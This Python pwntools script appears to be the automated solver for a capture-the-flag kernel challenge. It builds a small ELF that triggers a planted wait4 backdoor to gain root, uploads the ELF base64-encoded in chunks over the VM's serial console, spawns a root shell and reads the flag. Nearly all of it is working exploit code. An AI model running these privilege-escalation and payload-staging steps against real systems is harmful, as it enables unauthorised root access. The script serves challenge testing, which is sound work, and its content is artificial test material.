#!/usr/bin/env python3
# CI solver. The challenge patches kernel_wait4 so an invalid options bitmask
# runs `current->real_cred->uid.val = 0` (assignment, not a compare): any
# wait4() with a bad option flag sets the caller's uid to root. We drop a tiny
# ELF into the booted VM that does wait4(-1, 0, 0xffff, 0) then execve(/bin/sh)
# for a root shell, and read /flag from it.
#
# The ELF is uploaded base64'd in short chunks: the serial console runs in
# canonical mode, so a single line over ~4096 bytes gets truncated (losing the
# redirect) and commands sent during the ~20s boot are dropped entirely, so we
# sync on the shell prompt. (The CI deploy serves the VM under nsjail with no
# proof-of-work; the shipped Dockerfile is the real pwn.red/jail + PoW deploy.)
import sys
import base64

from pwn import ELF, context, log, remote, shellcraft

context.arch = "amd64"
context.log_level = "info"

HOST = sys.argv[1] if len(sys.argv) > 1 else "localhost"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 31337

lpe = ELF.from_assembly(
    shellcraft.amd64.linux.wait4(-1, 0, 0xFFFF, 0) + shellcraft.amd64.linux.sh()
).data
payload = base64.b64encode(lpe).decode()
PROMPT = b"~ $"

r = remote(HOST, PORT)
log.info("Waiting for the VM to boot (~5s delay + QEMU)")
r.recvuntil(PROMPT, timeout=180)  # busybox shell prompt (uid 31337)

log.info("Uploading the LPE ELF (%d b64 chars)", len(payload))
for i in range(0, len(payload), 256):
    r.sendline(b"printf %s " + payload[i : i + 256].encode() + b" >> /tmp/b")
    r.recvuntil(PROMPT)
r.sendline(b"base64 -d /tmp/b > /tmp/lpe && chmod +x /tmp/lpe")
r.recvuntil(PROMPT)

r.sendline(b"/tmp/lpe")  # wait4 sets uid=0, then execs a root shell
r.sendline(b"cat /flag")

flag = r.recvregex(rb"SSM\{[^}]*\}", timeout=60).decode()
print(flag[flag.index("SSM{"):])
